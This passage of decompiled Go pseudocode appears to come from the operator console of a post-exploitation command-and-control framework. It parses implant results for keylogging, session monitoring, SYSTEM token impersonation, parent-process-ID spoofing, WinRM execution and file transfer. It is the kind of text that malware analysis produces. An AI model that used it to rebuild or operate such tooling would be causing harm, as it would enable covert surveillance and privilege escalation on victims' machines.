                          *(_QWORD *)(v3332._0 + 24LL));
                runtime.deferreturn(v2354._0, v2354._1, v560, v561, v562, v563, v564, v565, v566);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
            }
            goto LABEL_1046;
          default:
            goto LABEL_1032;
        }
        v2354 = runtime.concatstring2(0, v1762, a2, a4, k);
        runtime.deferreturn(v2354._0, v2354._1, v1317, v1318, v1319, v1320, v1321, v1322, v1323);
        result._1 = v2354._1;
        result._0 = v2354._0;
        return result;
      }
      if ( ii <= 41970 )
      {
        switch ( ii )
        {
          case 40162LL:
            if ( a7 != 0 )
            {
              v2354._0 = a6;
              v2354._1 = a7;
              runtime.deferreturn(a1, a2, 40162, a4, (_DWORD)k, a6, a7, (_DWORD)a8, a9);
            }
            else
            {
              v2354._0 = "[-] No response from curl request";
              v2354._1 = 33;
              runtime.deferreturn(
                (unsigned int)"[-] No response from curl request",
                a2,
                40162,
                a4,
                (_DWORD)k,
                a6,
                0,
                (_DWORD)a8,
                a9);
            }
            result._1 = v2354._1;
            result._0 = v2354._0;
            return result;
          case 40764LL:
            main.addToBadgerMeta(a4, (__int64)k, (__int64)&unk_84C174, 3, a6, a7);
            v2354 = runtime.concatstring2(0, "[*] Current working directory: ", 31, v2396, v2398);
            runtime.deferreturn(v2354._0, v2354._1, v593, v594, v595, v596, v597, v598, v599);
            result._1 = v2354._1;
            result._0 = v2354._0;
            return result;
          case 41235LL:
            if ( a7 > 1 )
            {
              v3322 = strings.Split(a6, a7, &unk_910A68, 1);
              LODWORD(a2) = v3322._1;
              if ( (__int64)v3322._1 > 1 )
              {
                v2198 = (_QWORD *)v3322._0;
                v2670 = strings.Join(v3322._0 + 16LL, v3322._1 - 1LL, ii - 1, &unk_910A68, 1);
                v2354 = runtime.concatstring5(
                          0,
                          (unsigned int)"[*] Uploaded file '",
                          19,
                          v2670._0,
                          v2670._1,
                          (unsigned int)"' of ",
                          5,
                          *v2198,
                          v2198[1],
                          (__int64)" bytes",
                          6);
                runtime.deferreturn(v2354._0, v2354._1, v586, v587, v588, v589, v590, v591, v592);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
            }
            goto LABEL_1046;
          case 41261LL:
            qmemcpy(v2385, &off_920358, 4064);
            qmemcpy(v2384, &off_91C928, sizeof(v2384));
            v2382 = &unk_90EFE8;
            v2383[0] = 1;
            v2383[1] = &unk_90F120;
            v2383[2] = 1;
            v2383[3] = &unk_90F128;
            v2383[4] = 1;
            v2383[5] = L"#";
            v2383[6] = 1;
            v2383[7] = &unk_90F130;
            v2383[8] = 1;
            v2383[9] = &unk_90F138;
            v2383[10] = 1;
            v2383[11] = &unk_84BFCA;
            v2383[12] = 1;
            v2383[13] = &unk_910AD8;
            v2383[14] = 1;
            v2383[15] = &unk_90F0A8;
            v2383[16] = 1;
            v2383[17] = &unk_90F140;
            v2383[18] = 1;
            v2379 = &unk_90EFD8;
            v2380[0] = 1;
            v2380[1] = L"+";
            v2380[2] = 1;
            v2380[3] = &unk_90F148;
            v2380[4] = 1;
            v2380[5] = &unk_910A98;
            v2380[6] = 1;
            v2380[7] = &unk_90F150;
            v2380[8] = 1;
            v2380[9] = &unk_90F158;
            v2380[10] = 1;
            v2380[11] = &unk_90F160;
            v2380[12] = 1;
            v2367 = &unk_910A1C;
            v2368[0] = 1;
            v2368[1] = &unk_84BFBA;
            v2368[2] = 1;
            v2368[3] = &unk_910A20;
            v2368[4] = 1;
            v2368[5] = &unk_90F168;
            v2368[6] = 1;
            if ( a7 <= 1 )
            {
              v2354._0 = "[*] Keylogger started";
              v2354._1 = 21;
              runtime.deferreturn((unsigned int)"[*] Keylogger started", a2, 0, v567, v568, a6, a7, (_DWORD)a8, a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
            v3330 = strings.Split(a6, a7, unk_90EFF0, 1);
            cap = v3330._0;
            a2 = v3330._1;
            v1905 = v3330._1;
            v2209 = v3330._0;
            ii = 0;
            v17 = 23;
            k = "[*] Keylogger output:\n\n";
            while ( a2 > ii )
            {
              v2033 = v17;
              v2285 = k;
              v1973 = ii;
              v3331 = strings.Split(*(_QWORD *)(16 * ii + cap), *(_QWORD *)(16 * ii + cap + 8), &unk_910A68, 1);
              if ( (__int64)v3331._1 >= 2 )
              {
                v2239 = v3331._0;
                v2923 = strconv.Atoi(*(_QWORD *)(v3331._0 + 16LL), *(_QWORD *)(v3331._0 + 24LL));
                if ( v2923._1 != 0 )
                {
                  runtime.newproc(off_895748);
                  v1294 = v2033;
                  v1295 = v2285;
                }
                else
                {
                  a6 = *(_QWORD *)(v2239 + 8);
                  if ( a6 == 2 )
                  {
                    v1296 = *(_WORD **)v2239;
                    if ( **(_WORD **)v2239 == 16705 )
                    {
                      if ( v2923._0 >= 0x1Au )
                        runtime.panicIndex(v2923._0, 0, 26);
                      v2928 = runtime.concatstring2(0, v2285, v2033, v2384[2 * v2923._0], v2384[2 * v2923._0 + 1]);
                      v1295 = (const char *)v2928._0;
                      v1294 = v2928._1;
                    }
                    else
                    {
                      switch ( *v1296 )
                      {
                        case 0x4241:
                          if ( v2923._0 >= 0xAu )
                            runtime.panicIndex(v2923._0, 0, 10);
                          v2927 = runtime.concatstring2(0, v2285, v2033, v2383[2 * v2923._0 - 1], v2383[2 * v2923._0]);
                          v1295 = (const char *)v2927._0;
                          v1294 = v2927._1;
                          break;
                        case 0x4341:
                          if ( v2923._0 >= 7u )
                            runtime.panicIndex(v2923._0, 0, 7);
                          v2926 = runtime.concatstring2(0, v2285, v2033, v2380[2 * v2923._0 - 1], v2380[2 * v2923._0]);
                          v1295 = (const char *)v2926._0;
                          v1294 = v2926._1;
                          break;
                        case 0x4441:
                          if ( v2923._0 >= 4u )
                            runtime.panicIndex(v2923._0, 0, 4);
                          v2925 = runtime.concatstring2(0, v2285, v2033, v2368[2 * v2923._0 - 1], v2368[2 * v2923._0]);
                          v1295 = (const char *)v2925._0;
                          v1294 = v2925._1;
                          break;
                        case 0x4541:
                          if ( v2923._0 >= 0xFEu )
                            runtime.panicIndex(v2923._0, 0, 254);
                          v2924 = runtime.concatstring2(0, v2285, v2033, v2385[2 * v2923._0], v2385[2 * v2923._0 + 1]);
                          v1295 = (const char *)v2924._0;
                          v1294 = v2924._1;
                          break;
                        default:
                          v1294 = v2033;
                          v1295 = v2285;
                          break;
                      }
                    }
                  }
                  else
                  {
                    v1294 = v2033;
                    v1295 = v2285;
                  }
                }
              }
              else
              {
                v1294 = v2033;
                v1295 = v2285;
              }
              ii = v1973 + 1;
              v17 = v1294;
              k = v1295;
              cap = v2209;
              a2 = v1905;
            }
            goto LABEL_1859;
          case 41945LL:
            if ( a7 <= 1 )
              goto LABEL_1046;
            if ( a7 == 2 )
            {
              if ( *(_WORD *)a6 == 12849 )
              {
                v2354._0 = "[-] Crisis Monitor stopped";
                v2354._1 = 26;
                runtime.deferreturn(
                  (unsigned int)"[-] Crisis Monitor stopped",
                  a2,
                  41945,
                  a4,
                  (_DWORD)k,
                  a6,
                  2,
                  (_DWORD)a8,
                  a9);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
              if ( *(_WORD *)a6 == 12593 )
              {
                v2354._0 = "[+] Crisis Monitor started";
                v2354._1 = 26;
                runtime.deferreturn(
                  (unsigned int)"[+] Crisis Monitor started",
                  a2,
                  41945,
                  a4,
                  (_DWORD)k,
                  a6,
                  2,
                  (_DWORD)a8,
                  a9);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
            }
            v569 = strings.Split(a6, a7, &unk_910A68, 1)._1;
            LODWORD(a2) = v569;
            if ( v569 < 2 )
              goto LABEL_1046;
            v3323 = strings.Split(v2396, v2398, &unk_910A68, 1);
            if ( (__int64)v3323._1 < 2 )
            {
              a2 = 0;
              v1744 = nullptr;
              goto LABEL_1277;
            }
            v2328 = v3323._0;
            v570 = *(_QWORD *)(v3323._0 + 8LL);
            a6 = *(_QWORD *)v3323._0;
            if ( v570 == 3 && *(_WORD *)a6 == 12594 && *(_BYTE *)(a6 + 2) == 56 )
            {
              if ( *(_QWORD *)(v3323._0 + 24LL) == 1 )
              {
                a6 = *(_QWORD *)(v3323._0 + 16LL);
                switch ( *(_BYTE *)a6 )
                {
                  case 'A':
                    if ( v3323._1 < 4u )
                      runtime.panicSliceB(4, v3323._1);
                    v2635 = strings.Join(
                              v3323._0 + (((4 - ii) >> 63) & 0x40uLL),
                              v3323._1 - 4LL,
                              ii - 4,
                              &unk_910A68,
                              1);
                    v3329 = strings.TrimSuffix(v2635._0, v2635._1, unk_90EFF0, 1);
                    v2355 = 0;
                    v571 = runtime.convTstring(v3329._0, v3329._1);
                    *(_QWORD *)&v2355 = &RTYPE_string;
                    *((_QWORD *)&v2355 + 1) = v571;
                    v2636 = fmt.Sprintf("%s [CM] AC Power ", 17, &v2355, 1, 1);
                    v2637 = runtime.concatstring2(0, 0, 0, v2636._0, v2636._1);
                    if ( *(_QWORD *)(v2328 + 40) == 1 && **(_BYTE **)(v2328 + 32) == 48 )
                    {
                      v2638 = runtime.concatstring2(0, v2637._0, v2637._1, "Disconnected: ", 14);
                      v1765 = v2638._0;
                      v1766 = v2638._1;
                    }
                    else
                    {
                      v2639 = runtime.concatstring2(0, v2637._0, v2637._1, "Connected: ", 11);
                      v1765 = v2639._0;
                      v1766 = v2639._1;
                    }
                    v2640 = runtime.concatstring3(
                              0,
                              v1765,
                              v1766,
                              *(_QWORD *)(v2328 + 48),
                              *(_QWORD *)(v2328 + 56),
                              "% Remaining\n",
                              12);
                    v1744 = (const char *)v2640._0;
                    a2 = v2640._1;
                    break;
                  case '4':
                    v2644 = strings.Join(
                              (((2 - ii) >> 63) & 0x20uLL) + v3323._0,
                              v3323._1 - 2LL,
                              ii - 2,
                              &unk_910A68,
                              1);
                    v3327 = strings.TrimSuffix(v2644._0, v2644._1, unk_90EFF0, 1);
                    v2355 = 0;
                    v573 = runtime.convTstring(v3327._0, v3327._1);
                    *(_QWORD *)&v2355 = &RTYPE_string;
                    *((_QWORD *)&v2355 + 1) = v573;
                    v2645 = fmt.Sprintf("%s [CM] System Suspended\n", 25, &v2355, 1, 1);
                    v2646 = runtime.concatstring2(0, 0, 0, v2645._0, v2645._1);
                    v1744 = (const char *)v2646._0;
                    a2 = v2646._1;
                    break;
                  case '7':
                    v2641 = strings.Join(
                              (((2 - ii) >> 63) & 0x20uLL) + v3323._0,
                              v3323._1 - 2LL,
                              ii - 2,
                              &unk_910A68,
                              1);
                    v3328 = strings.TrimSuffix(v2641._0, v2641._1, unk_90EFF0, 1);
                    v2355 = 0;
                    v572 = runtime.convTstring(v3328._0, v3328._1);
                    *(_QWORD *)&v2355 = &RTYPE_string;
                    *((_QWORD *)&v2355 + 1) = v572;
                    v2642 = fmt.Sprintf("%s [CM] System Resumed\n", 23, &v2355, 1, 1);
                    v2643 = runtime.concatstring2(0, 0, 0, v2642._0, v2642._1);
                    v1744 = (const char *)v2643._0;
                    a2 = v2643._1;
                    break;
                  default:
                    a2 = 0;
                    v1744 = nullptr;
                    break;
                }
              }
              else
              {
                a2 = 0;
                v1744 = nullptr;
              }
              goto LABEL_1277;
            }
            if ( v570 == 2 )
            {
              if ( *(_WORD *)a6 == 12593 )
              {
                v2647 = strings.Join((((1 - ii) >> 63) & 0x10uLL) + v3323._0, v3323._1 - 1LL, ii - 1, &unk_910A68, 1);
                v3324 = strings.TrimSuffix(v2647._0, v2647._1, unk_90EFF0, 1);
                v2355 = 0;
                v575 = runtime.convTstring(v3324._0, v3324._1);
                *(_QWORD *)&v2355 = &RTYPE_string;
                *((_QWORD *)&v2355 + 1) = v575;
                v2648 = fmt.Sprintf("%s [CM] Session Logoff\n", 23, &v2355, 1, 1);
                v2649 = runtime.concatstring2(0, 0, 0, v2648._0, v2648._1);
                v1744 = (const char *)v2649._0;
                a2 = v2649._1;
                goto LABEL_1277;
              }
              v574 = false;
            }
            else
            {
              v574 = v570 == 3;
            }
            if ( v574 )
            {
              if ( *(_WORD *)a6 == 16946 )
              {
                if ( *(_BYTE *)(a6 + 2) == 49 )
                {
                  v2650 = strings.Join(v3323._0 + (((2 - ii) >> 63) & 0x20uLL), v3323._1 - 2LL, ii - 2, &unk_910A68, 1);
                  v3325 = strings.TrimSuffix(v2650._0, v2650._1, unk_90EFF0, 1);
                  a6 = *(_QWORD *)(v2328 + 24);
                  if ( a6 == 1 )
                  {
                    ii = *(_QWORD *)(v2328 + 16);
                    switch ( *(_BYTE *)ii )
                    {
                      case '1':
                        v2355 = 0;
                        v584 = runtime.convTstring(v3325._0, v3325._1);
                        *(_QWORD *)&v2355 = &RTYPE_string;
                        *((_QWORD *)&v2355 + 1) = v584;
                        v2665 = fmt.Sprintf("%s [CM] Console Session Connected\n", 34, &v2355, 1, 1);
                        v2666 = runtime.concatstring2(0, 0, 0, v2665._0, v2665._1);
                        v1744 = (const char *)v2666._0;
                        a2 = v2666._1;
                        break;
                      case '2':
                        v2355 = 0;
                        v583 = runtime.convTstring(v3325._0, v3325._1);
                        *(_QWORD *)&v2355 = &RTYPE_string;
                        *((_QWORD *)&v2355 + 1) = v583;
                        v2663 = fmt.Sprintf("%s [CM] Console Session Disconnected\n", 37, &v2355, 1, 1);
                        v2664 = runtime.concatstring2(0, 0, 0, v2663._0, v2663._1);
                        v1744 = (const char *)v2664._0;
                        a2 = v2664._1;
                        break;
                      case '3':
                        v2355 = 0;
                        v582 = runtime.convTstring(v3325._0, v3325._1);
                        *(_QWORD *)&v2355 = &RTYPE_string;
                        *((_QWORD *)&v2355 + 1) = v582;
                        v2661 = fmt.Sprintf("%s [CM] Remote Terminal Connected\n", 34, &v2355, 1, 1);
                        v2662 = runtime.concatstring2(0, 0, 0, v2661._0, v2661._1);
                        v1744 = (const char *)v2662._0;
                        a2 = v2662._1;
                        break;
                      case '4':
                        v2355 = 0;
                        v581 = runtime.convTstring(v3325._0, v3325._1);
                        *(_QWORD *)&v2355 = &RTYPE_string;
                        *((_QWORD *)&v2355 + 1) = v581;
                        v2659 = fmt.Sprintf("%s [CM] Remote Terminal Disconnected\n", 37, &v2355, 1, 1);
                        v2660 = runtime.concatstring2(0, 0, 0, v2659._0, v2659._1);
                        v1744 = (const char *)v2660._0;
                        a2 = v2660._1;
                        break;
                      case '5':
                        v2355 = 0;
                        v580 = runtime.convTstring(v3325._0, v3325._1);
                        *(_QWORD *)&v2355 = &RTYPE_string;
                        *((_QWORD *)&v2355 + 1) = v580;
                        v2657 = fmt.Sprintf("%s [CM] User Logon\n", 19, &v2355, 1, 1);
                        v2658 = runtime.concatstring2(0, 0, 0, v2657._0, v2657._1);
                        v1744 = (const char *)v2658._0;
                        a2 = v2658._1;
                        break;
                      case '6':
                        v2355 = 0;
                        v579 = runtime.convTstring(v3325._0, v3325._1);
                        *(_QWORD *)&v2355 = &RTYPE_string;
                        *((_QWORD *)&v2355 + 1) = v579;
                        v2655 = fmt.Sprintf("%s [CM] User Logoff\n", 20, &v2355, 1, 1);
                        v2656 = runtime.concatstring2(0, 0, 0, v2655._0, v2655._1);
                        v1744 = (const char *)v2656._0;
                        a2 = v2656._1;
                        break;
                      case '7':
                        v2355 = 0;
                        v578 = runtime.convTstring(v3325._0, v3325._1);
                        *(_QWORD *)&v2355 = &RTYPE_string;
                        *((_QWORD *)&v2355 + 1) = v578;
                        v2653 = fmt.Sprintf("%s [CM] Session Locked\n", 23, &v2355, 1, 1);
                        v2654 = runtime.concatstring2(0, 0, 0, v2653._0, v2653._1);
                        v1744 = (const char *)v2654._0;
                        a2 = v2654._1;
                        break;
                      case '8':
                        v2355 = 0;
                        v577 = runtime.convTstring(v3325._0, v3325._1);
                        *(_QWORD *)&v2355 = &RTYPE_string;
                        *((_QWORD *)&v2355 + 1) = v577;
                        v2651 = fmt.Sprintf("%s [CM] Session Unlocked\n", 25, &v2355, 1, 1);
                        v2652 = runtime.concatstring2(0, 0, 0, v2651._0, v2651._1);
                        v1744 = (const char *)v2652._0;
                        a2 = v2652._1;
                        break;
                      default:
                        a2 = 0;
                        v1744 = nullptr;
                        break;
                    }
                  }
                  else
                  {
                    a2 = 0;
                    v1744 = nullptr;
                  }
                  goto LABEL_1277;
                }
                v576 = v570 == 2;
              }
              else
              {
                v576 = v570 == 2;
              }
            }
            else
            {
              v576 = v570 == 2;
            }
            if ( v576 )
            {
              if ( *(_WORD *)a6 == 13873 )
              {
                v2667 = strings.Join((((1 - ii) >> 63) & 0x10uLL) + v3323._0, v3323._1 - 1LL, ii - 1, &unk_910A68, 1);
                v3326 = strings.TrimSuffix(v2667._0, v2667._1, unk_90EFF0, 1);
                v2355 = 0;
                v585 = runtime.convTstring(v3326._0, v3326._1);
                *(_QWORD *)&v2355 = &RTYPE_string;
                *((_QWORD *)&v2355 + 1) = v585;
                v2668 = fmt.Sprintf("%s [CM] Session Ended\n", 22, &v2355, 1, 1);
                v2669 = runtime.concatstring2(0, 0, 0, v2668._0, v2668._1);
                v1744 = (const char *)v2669._0;
                a2 = v2669._1;
              }
              else
              {
                a2 = 0;
                v1744 = nullptr;
              }
            }
            else
            {
              a2 = 0;
              v1744 = nullptr;
            }
            goto LABEL_1277;
          case 41970LL:
            if ( a7 == 2 )
            {
              if ( *(_WORD *)a6 == 16961 )
              {
                v2354._0 = "[+] Drive mounted";
                v2354._1 = 17;
                runtime.deferreturn((unsigned int)"[+] Drive mounted", a2, 41970, a4, (_DWORD)k, a6, 2, (_DWORD)a8, a9);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
              if ( *(_WORD *)a6 == 16705 )
              {
                v2354._0 = "[+] Drive unmounted";
                v2354._1 = 19;
                runtime.deferreturn(
                  (unsigned int)"[+] Drive unmounted",
                  a2,
                  41970,
                  a4,
                  (_DWORD)k,
                  a6,
                  2,
                  (_DWORD)a8,
                  a9);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
            }
            goto LABEL_1046;
          default:
            goto LABEL_1032;
        }
      }
      if ( ii > 43492 )
      {
        if ( ii <= 45289 )
        {
          if ( ii == 44651 )
          {
            if ( a7 <= 1 )
            {
              v2354._0 = "[*] Impersonated 'NT AUTHORITY\\SYSTEM'";
              v2354._1 = 38;
              runtime.deferreturn(
                (unsigned int)"[*] Impersonated 'NT AUTHORITY\\SYSTEM'",
                a2,
                44651,
                a4,
                (_DWORD)k,
                a6,
                a7,
                (_DWORD)a8,
                a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
            v3315 = strings.Split(a6, a7, &unk_910A68, 1);
            LODWORD(a1) = v3315._0;
            LODWORD(a2) = v3315._1;
            if ( (__int64)v3315._1 < 2 )
              goto LABEL_1032;
            v3316 = strings.Split(v2396, v2398, &unk_910A68, 1);
            if ( v3316._1 == 0 )
              runtime.panicSliceB(1, 0);
            v2201 = (_QWORD *)v3316._0;
            v2683 = strings.Join(v3316._0 + (((1 - v772) >> 63) & 0x10uLL), v3316._1 - 1LL, v772 - 1, &unk_910A68, 1);
            v2357 = 0;
            v2358 = 0;
            v773 = runtime.convTstring(v2683._0, v2683._1);
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = v773;
            v774 = runtime.convTstring(*v2201, v2201[1]);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v774;
            v2354 = fmt.Sprintf(
                      "[*] Executed process with duplicated 'NT AUTHORITY\\SYSTEM' token [%s] => %s",
                      75,
                      &v2357,
                      2,
                      2);
            runtime.deferreturn(v2354._0, v2354._1, v775, v776, v777, v778, v779, v780, v781);
            result._1 = v2354._1;
            result._0 = v2354._0;
          }
          else
          {
            if ( ii != 45289 )
              goto LABEL_1032;
            if ( a7 <= 1 )
              goto LABEL_1046;
            v3313 = strings.Split(a6, a7, &unk_910A68, 1);
            if ( (__int64)v3313._1 <= 1 )
            {
              a2 = 0;
              v1744 = nullptr;
              goto LABEL_1277;
            }
            if ( *(_QWORD *)(v3313._0 + 8LL) != 2 )
              goto LABEL_891;
            v2205 = (_QWORD *)v3313._0;
            a6 = *(_QWORD *)v3313._0;
            if ( **(_WORD **)v3313._0 == 16705 )
            {
              if ( (__int64)v3313._1 >= 5 )
              {
                v2684 = strings.Join(v3313._0 + 64LL, v3313._1 - 4LL, ii - 4, &unk_910A68, 1);
                v2363 = 0;
                v2364 = 0;
                v2365 = 0;
                v2366 = 0;
                v782 = runtime.convTstring(v2684._0, v2684._1);
                *(_QWORD *)&v2363 = &RTYPE_string;
                *((_QWORD *)&v2363 + 1) = v782;
                v783 = runtime.convTstring(v2205[2], v2205[3]);
                *(_QWORD *)&v2364 = &RTYPE_string;
                *((_QWORD *)&v2364 + 1) = v783;
                v784 = runtime.convTstring(v2205[4], v2205[5]);
                *(_QWORD *)&v2365 = &RTYPE_string;
                *((_QWORD *)&v2365 + 1) = v784;
                v785 = runtime.convTstring(v2205[6], v2205[7]);
                *(_QWORD *)&v2366 = &RTYPE_string;
                *((_QWORD *)&v2366 + 1) = v785;
                v2685 = fmt.Sprintf("[*] Process '%s' [%s:%s] created with spoofed PPID: %s", 54, &v2363, 4, 4);
                v1744 = (const char *)v2685._0;
                a2 = v2685._1;
              }
              else
              {
                a2 = 0;
                v1744 = nullptr;
              }
              goto LABEL_1277;
            }
            switch ( *(_WORD *)a6 )
            {
              case 0x4241:
                if ( (__int64)v3313._1 >= 4 )
                {
                  v2686 = strings.Join(v3313._0 + (((3 - ii) >> 63) & 0x30uLL), v3313._1 - 3LL, ii - 3, &unk_910A68, 1);
                  v2359 = 0;
                  v2360 = 0;
                  v2361 = 0;
                  v786 = runtime.convTstring(v2686._0, v2686._1);
                  *(_QWORD *)&v2359 = &RTYPE_string;
                  *((_QWORD *)&v2359 + 1) = v786;
                  v787 = runtime.convTstring(v2205[2], v2205[3]);
                  *(_QWORD *)&v2360 = &RTYPE_string;
                  *((_QWORD *)&v2360 + 1) = v787;
                  v788 = runtime.convTstring(v2205[4], v2205[5]);
                  *(_QWORD *)&v2361 = &RTYPE_string;
                  *((_QWORD *)&v2361 + 1) = v788;
                  v2687 = fmt.Sprintf("[*] Suspended process '%s' [%s:%s] created", 42, &v2359, 3, 3);
                  v1744 = (const char *)v2687._0;
                  a2 = v2687._1;
                }
                else
                {
                  a2 = 0;
                  v1744 = nullptr;
                }
                goto LABEL_1277;
              case 0x4341:
                if ( (__int64)v3313._1 >= 4 )
                {
                  v2688 = strings.Join(v3313._0 + (((3 - ii) >> 63) & 0x30uLL), v3313._1 - 3LL, ii - 3, &unk_910A68, 1);
                  v2359 = 0;
                  v2360 = 0;
                  v2361 = 0;
                  v789 = runtime.convTstring(v2688._0, v2688._1);
                  *(_QWORD *)&v2359 = &RTYPE_string;
                  *((_QWORD *)&v2359 + 1) = v789;
                  v790 = runtime.convTstring(v2205[2], v2205[3]);
                  *(_QWORD *)&v2360 = &RTYPE_string;
                  *((_QWORD *)&v2360 + 1) = v790;
                  v791 = runtime.convTstring(v2205[4], v2205[5]);
                  *(_QWORD *)&v2361 = &RTYPE_string;
                  *((_QWORD *)&v2361 + 1) = v791;
                  v2689 = fmt.Sprintf("[*] Process '%s' [%s:%s] created", 32, &v2359, 3, 3);
                  v1744 = (const char *)v2689._0;
                  a2 = v2689._1;
                }
                else
                {
                  a2 = 0;
                  v1744 = nullptr;
                }
                goto LABEL_1277;
              case 0x4441:
                v2690 = strings.Join((((1 - ii) >> 63) & 0x10uLL) + v3313._0, v3313._1 - 1LL, ii - 1, &unk_910A68, 1);
                v3314 = strings.Split(v2690._0, v2690._1, unk_90EFF0, 1);
                if ( (__int64)v3314._1 > 1 )
                {
                  v2204 = (_QWORD *)v3314._0;
                  v2691 = strings.Join(v3314._0 + 16LL, v3314._1 - 1LL, v792 - 1, unk_90EFF0, 1);
                  v2159 = v2691._0;
                  v1873 = v2691._1;
                  v2355 = 0;
                  v801 = runtime.convTstring(*v2204, v2204[1]);
                  *(_QWORD *)&v2355 = &RTYPE_string;
                  *((_QWORD *)&v2355 + 1) = v801;
                  v2692 = fmt.Sprintf("[*] Output from process '%s':\n", 30, &v2355, 1, 1);
                  v2354 = runtime.concatstring2(0, v2692._0, v2692._1, v2159, v1873);
                  runtime.deferreturn(v2354._0, v2354._1, v802, v803, v804, v805, v806, v807, v808);
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                }
                else
                {
                  v2355 = 0;
                  if ( v3314._1 == 0 )
                    runtime.panicIndex(0, 0, 0);
                  v793 = runtime.convTstring(*(_QWORD *)v3314._0, *(_QWORD *)(v3314._0 + 8LL));
                  *(_QWORD *)&v2355 = &RTYPE_string;
                  *((_QWORD *)&v2355 + 1) = v793;
                  v2354 = fmt.Sprintf("[*] No output from '%s'", 23, &v2355, 1, 1);
                  runtime.deferreturn(v2354._0, v2354._1, v794, v795, v796, v797, v798, v799, v800);
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                }
                break;
              default:
LABEL_891:
                a2 = 0;
                v1744 = nullptr;
                goto LABEL_1277;
            }
          }
          return result;
        }
        if ( ii == 45898 )
        {
          if ( a7 == 0 )
            goto LABEL_900;
          if ( a7 == 2 && *(_WORD *)a6 == 16705 )
          {
            v2354._0 = "[-] Winrm host not configured. Use the 'set winrm_config' command to configure remote host";
            v2354._1 = 90;
            runtime.deferreturn(
              (unsigned int)"[-] Winrm host not configured. Use the 'set winrm_config' command to configure remote host",
              a2,
              45898,
              a4,
              (_DWORD)k,
              a6,
              2,
              (_DWORD)a8,
              a9);
            result._1 = v2354._1;
            result._0 = v2354._0;
          }
          else
          {
            v2354 = runtime.concatstring2(0, "[+] WinRM Output:\n", 18, a6, a7);
            runtime.deferreturn(v2354._0, v2354._1, v809, v810, v811, v812, v813, v814, v815);
            result._1 = v2354._1;
            result._0 = v2354._0;
          }
          return result;
        }
        if ( ii != 46033 )
          goto LABEL_1032;
        if ( a7 <= 1 )
          goto LABEL_1046;
        v3297 = strings.Split(a6, a7, unk_90EFF0, 1);
        LODWORD(a2) = v3297._1;
        if ( v3297._1 == 0 )
          goto LABEL_1046;
        v1996 = ii;
        v2250 = v3297._0;
        v1994 = v3297._1;
        v2693 = strconv.Atoi(*(_QWORD *)v3297._0, *(_QWORD *)(v3297._0 + 8LL));
        LODWORD(a2) = v2693._1;
        if ( v2693._1 == 0 )
        {
          v1835 = v2693._0;
          v2694 = strings.Join(v2250 + (((1 - v1996) >> 63) & 0x10uLL), v1994 - 1, v1996 - 1, unk_90EFF0, 1);
          LODWORD(a2) = v2694._1;
          v817 = v816;
          ii = (__int64)jpt_752242;
          switch ( v1835 )
          {
            case 1LL:
              if ( v2694._1 == 0 )
              {
                v2354._0 = "[-] No downloads in queue";
                v2354._1 = 25;
                runtime.deferreturn(
                  (unsigned int)"[-] No downloads in queue",
                  0,
                  (unsigned int)jpt_752242,
                  a4,
                  (_DWORD)k,
                  a6,
                  a7,
                  (_DWORD)a8,
                  a9);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
              v3311 = strings.Split(v2694._0, v2694._1, unk_90EFF0, 1);
              cap = v3311._0;
              a2 = v3311._1;
              v2056 = v3311._1;
              v2308.cap = v3311._0;
              ii = 0;
              v17 = 23;
              k = "[+] Queued Downloads:\n\n";
              while ( a2 > ii )
              {
                a6 = ii;
                v1287 = 16 * ii;
                a7 = *(_QWORD *)(v1287 + cap + 8);
                a8 = *(_BYTE **)(v1287 + cap);
                if ( a7 > 1 )
                {
                  v2007 = v17;
                  v2259 = k;
                  v2086 = a6;
                  v3312 = strings.Split(a8, a7, &unk_910A68, 1);
                  if ( v3312._1 == 0 )
                    runtime.panicIndex(0, 0, 0);
                  v2326 = (void **)v3312._0;
                  v2069 = v1288;
                  v2068 = v3312._1;
                  v2919 = runtime.concatstring3(
                            0,
                            "  - Task-",
                            9,
                            *(_QWORD *)v3312._0,
                            *(_QWORD *)(v3312._0 + 8LL),
                            &unk_84BFCD,
                            2);
                  v1289 = v2326;
                  v2326[1] = (void *)v2919._1;
                  if ( dword_B89DB0 != 0 )
                  {
                    v1290 = runtime.gcWriteBarrier2();
                    *v1290 = (void *)v2919._0;
                    v1290[1] = *v1289;
                  }
                  *v1289 = (void *)v2919._0;
                  len = 16 * (v2068 - 1);
                  v2920 = runtime.concatstring3(
                            0,
                            &unk_84C18F,
                            3,
                            *(void **)((char *)v1289 + len),
                            *(void **)((char *)v1289 + len + 8),
                            " % completed",
                            12);
                  v1291 = len;
                  v1292 = v2326;
                  *(void **)((char *)v2326 + len + 8) = (void *)v2920._1;
                  if ( dword_B89DB0 != 0 )
                  {
                    v1293 = runtime.gcWriteBarrier2();
                    *v1293 = (void *)v2920._0;
                    v1293[1] = *(void **)((char *)v1292 + v1291);
                  }
                  *(void **)((char *)v1292 + v1291) = (void *)v2920._0;
                  v2921 = strings.Join(v1292, v2068, v2069, &unk_910A68, 1);
                  v2922 = runtime.concatstring3(0, v2259, v2007, v2921._0, v2921._1, unk_90EFF0, 1);
                  a6 = v2086;
                  v17 = v2922._1;
                  k = (const char *)v2922._0;
                  cap = v2308.cap;
                  a2 = v2056;
                }
                ii = a6 + 1;
              }
              goto LABEL_1859;
            case 2LL:
              if ( v2694._1 == 0 || v2694._1 == 1 && *(_BYTE *)v2694._0 == 48 )
              {
                v2354._0 = "[-] Parent process Id spoofing is disabled";
                v2354._1 = 42;
                runtime.deferreturn(
                  (unsigned int)"[-] Parent process Id spoofing is disabled",
                  v2694._1,
                  (unsigned int)jpt_752242,
                  a4,
                  (_DWORD)k,
                  a6,
                  a7,
                  (_DWORD)a8,
                  a9);
                result._1 = v2354._1;
                result._0 = v2354._0;
              }
              else
              {
